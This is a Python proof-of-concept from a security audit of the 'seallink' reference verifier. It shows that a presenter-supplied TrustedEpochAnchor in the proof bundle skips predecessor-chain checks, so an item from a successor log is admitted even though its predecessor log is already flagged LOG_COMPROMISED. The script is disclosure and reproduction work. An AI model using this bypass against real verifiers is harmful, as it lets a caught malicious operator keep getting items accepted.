#!/usr/bin/env python3
"""
LOGS-02 (BLOCKER): a PRESENTER-supplied `TrustedEpochAnchor` (carried in the proof bundle
`log_ctx`) makes a stateful verifier BYPASS a durable `LOG_COMPROMISED` closure it already holds
on a predecessor log, ADMITting a log-tracked item in a successor (handover) log.

Root cause (provenance): SPEC-05 §6 describes `TrustedEpochAnchor` as "an optional LOCAL POLICY
input" that defenders "MUST pin ... in verifier policy" (SPEC-05:155,158). But the reference reads
it from the presenter-controlled bundle: `_verify_log_tracked_item` does
`eff_anchor = trusted_epoch_anchor if ... else log_ctx.get("trusted_epoch_anchor")`
(tools/seallink_verifier.py:10072), and the credential/notary_act/release runners expose NO
verifier-policy anchor channel (vectors/RUNNERS.md:185-187) -- the shipped suite itself feeds the
anchor via `log_ctx` (e.g. case `d19-mc5-sri-cross-handover-tea-admit`).

Harm: when `verify_log_checkpoint` sees an anchor matching the current (successor) log and no
`predecessor_chain`, it takes `pred_term_dr` from the anchor and SKIPS
`_authenticate_predecessor_chain` entirely (tools/seallink_verifier.py:8912-8913) -- which is the
sole site of the mandated check "refusing `LOG_COMPROMISED` if any predecessor `log_id` is closed"
(SPEC-05:179) and the "unconditionally block[s] ... across all verifier modes" guarantee
(SPEC-05:208). A caught malicious operator (verifier holds durable `LOG_COMPROMISED` on L1) thus
keeps getting items in successor L2 admitted simply by attaching a self-crafted anchor.

This also yields divergent verdicts between two conformant verifiers on identical confirmed-chain +
journal facts (one pinning its own/none anchor REFUSES; one honoring the presenter's log_ctx anchor
ADMITs) -- an un-healable split-brain once v1.0 is frozen.

Baseline reference: published vector `d13-mk-handover-closed-predecessor-log-refuse`
(vectors/security-conformance.json) mandates REFUSE LOG_COMPROMISED for exactly this handover.
"""
import sys, os, copy

def _find_repo():
    d = os.path.abspath(os.path.dirname(__file__))
    while d != "/":
        if os.path.exists(os.path.join(d, "tools", "seallink_verifier.py")):
            return d
        d = os.path.dirname(d)
    raise SystemExit("repo root not found")

REPO = _find_repo()
sys.path.insert(0, os.path.join(REPO, "tools"))
sys.dont_write_bytecode = True
import seallink_ref as sl
import seallink_verifier as sv
import build_refusal_matrix as rm
import build_draft11_suite as d11

GEN = rm.GENESIS_MAIN
_h32 = d11._h32
_spk = d11._spk_hex


def main() -> int:
    # L1 (eco): notary log with a terminal cp3 that hands over to L2.
    eco = d11._build_log_ecosystem("logs02", role="notary", with_4_checkpoints=True)
    ho_term_p = copy.deepcopy(eco["cp3_env"]["payload"])
    ho_term_p["terminal"] = True
    ho_term_p.pop("next_log_policy", None); ho_term_p.pop("next_log_vout", None)
    ho_term_p["handover_next_policy"] = eco["seal_pol"]; ho_term_p["handover_next_vout"] = 1
    ho_term_env = sl.sign_envelope(ho_term_p, [eco["iss_role"]["sk"]]); ho_term_ca = sl.content_addr(ho_term_env)

    ch = copy.deepcopy(eco["chain_at_cp3"]); rm.sync_chain_tip(ch, height=750004)
    cp2_1_tx = _h32("logs02-l2-cp1")
    ch["txs"][eco["cp3_tx"]]["opreturn_hex"] = sl.encode_opreturn(0x14, ho_term_ca).hex()
    ch["txs"][eco["cp3_tx"]]["outputs"] = {"1": {"script_pubkey_hex": _spk(eco["seal_pol"]), "spent_by_txid": cp2_1_tx}}

    gen2_op = {"txid": eco["cp3_tx"], "vout": 1}
    l2 = sl.compute_log_id("main", GEN, "notary", eco["iss_name"], eco["iss_reg"], gen2_op,
                           predecessor_log_id=eco["log_id"], predecessor_terminal_denials_root=ho_term_p["denials_root"])

    # Fresh clean notary act minted in successor log L2, batched into L2's seq-1 checkpoint.
    art = {"digest": _h32("logs02-art"), "scheme": "sha256"}; tid = sl.artifact_target_id(art)
    item_p = {"act_kind": "artifact-notarization", "attested_at": 1795219000,
              "details": {"artifact_identity": art, "claims": [{"claim_id": "seallink.org/x", "verdict": "pass"}],
                          "kind": "artifact-notarization"},
              "genesis": GEN, "lifecycle": "log_tracked", "log_id": l2, "network": "main",
              "notary": eco["iss_role_pin"], "target_sha256": tid,
              "tip_hash": ch["tip_hash"], "tip_height": ch["tip_height"], "type": "seallink-notary/1"}
    item_env = sl.sign_envelope(item_p, [eco["iss_role"]["sk"]]); item_id = sl.object_id(item_p)
    dk = f"act:{item_id}|*"
    entry = sl.log_entry_digest(0x01, sl.content_addr(item_env))
    b_root, b_proofs = sl.build_log_batch_root([entry])

    cp2_1_p = {"batch_count": 1, "batch_root": b_root, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
               "cumulative_entries_count": 1, "denials_root": ho_term_p["denials_root"], "genesis": GEN,
               "genesis_seal_outpoint": gen2_op, "issuer": eco["iss_role_pin"], "log_id": l2, "network": "main",
               "next_log_policy": eco["seal_pol"], "next_log_vout": 1, "predecessor_log_id": eco["log_id"],
               "predecessor_terminal_denials_root": ho_term_p["denials_root"], "prev_log_outpoint": gen2_op,
               "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1"}
    cp2_1_env = sl.sign_envelope(cp2_1_p, [eco["iss_role"]["sk"]]); cp2_1_ca = sl.content_addr(cp2_1_env)
    ch["txs"][cp2_1_tx] = {"block_hash": _h32("logs02-blk-l2cp1"), "confirmed_height": 749999,
                           "inputs": [sv.make_segwit_input(eco["cp3_tx"], 1)],
                           "opreturn_hex": sl.encode_opreturn(0x14, cp2_1_ca).hex(),
                           "outputs": {"1": {"script_pubkey_hex": _spk(eco["seal_pol"])}}}
    pred_chain = [{"checkpoint": ho_term_env, "checkpoint_txid": eco["cp3_tx"]}]

    # Presenter-crafted TrustedEpochAnchor pinning L2's own seq-1 checkpoint (all fields match real
    # on-chain / signed values; nothing forged). Names L1 as predecessor so log_id derives to L2.
    anchor = {"log_id": l2, "issuer_name": eco["iss_name"], "issuer_registration": eco["iss_reg"],
              "genesis_seal_outpoint": gen2_op, "checkpoint_state_id": sl.checkpoint_state_id(cp2_1_p),
              "checkpoint_txid": cp2_1_tx, "denials_root": ho_term_p["denials_root"],
              "predecessor_log_id": eco["log_id"], "predecessor_terminal_denials_root": ho_term_p["denials_root"]}

    rm.normalize_chain_fixture(ch, wire_context={"checkpoint": cp2_1_env, "predecessor_chain": pred_chain,
                               "trusted_epoch_anchor": anchor, "notary": item_env, "head_checkpoint": ho_term_env},
                               upgrade_witness_w=True, strip_bare_opreturn=False)

    def journal_with_closed_predecessor():
        # Verifier already proved L1 compromised (durable LOG_COMPROMISED closure on predecessor log_id).
        return sv.FencedJournal.from_dict({"journal_id": _h32("logs02-j"), "initial_entries": [{
            "kind": "closure", "body": {"cause": "LOG_COMPROMISED", "observed_at": 1795220000,
            "observed_height": 750000,
            "subject": {"log_id": eco["log_id"], "role": "notary", "subject_kind": "log"}}}]})

    smt_absent = sl.smt_prove(eco["kv3"], dk)  # dk absent within the inherited denials_root
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, enforce_schemas=True)

    # Honest verification via predecessor_chain -> the mandated REFUSE LOG_COMPROMISED.
    lc_honest = {"checkpoint": cp2_1_env, "checkpoint_txid": cp2_1_tx, "batch_proof": b_proofs[entry],
                 "smt_proof": smt_absent, "predecessor_chain": copy.deepcopy(pred_chain)}
    r_honest = v.verify_notary_act(item_env, None, sv.ChainView(ch),
                                   journal=journal_with_closed_predecessor(), log_ctx=copy.deepcopy(lc_honest))
    print(f"[honest  ] verify_notary_act (predecessor_chain): {r_honest.verdict} {r_honest.refusal_code}")

    # Presenter supplies a TrustedEpochAnchor in log_ctx (no predecessor_chain) -> closure bypassed.
    lc_tea = {"checkpoint": cp2_1_env, "checkpoint_txid": cp2_1_tx, "batch_proof": b_proofs[entry],
              "smt_proof": smt_absent, "trusted_epoch_anchor": anchor}
    r_tea = v.verify_notary_act(item_env, None, sv.ChainView(ch),
                                journal=journal_with_closed_predecessor(), log_ctx=copy.deepcopy(lc_tea))
    print(f"[exploit ] verify_notary_act (presenter TEA)    : {r_tea.verdict} {r_tea.refusal_code}")

    ok = (r_honest.verdict == "REFUSE" and r_honest.refusal_code == "LOG_COMPROMISED"
          and r_tea.verdict == "ADMIT")
    if ok:
        print("CONFIRMED: a presenter-supplied TrustedEpochAnchor in log_ctx bypasses the verifier's own "
              "durable LOG_COMPROMISED closure on the predecessor log, ADMITting a successor-log item that "
              "the mandated predecessor-closure check (SPEC-05:179) refuses -> compromise bypass + "
              "conformant-verifier split-brain.")
        return 0
    print(f"NOT REPRODUCED: honest={r_honest.verdict}/{r_honest.refusal_code} tea={r_tea.verdict}/{r_tea.refusal_code}")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
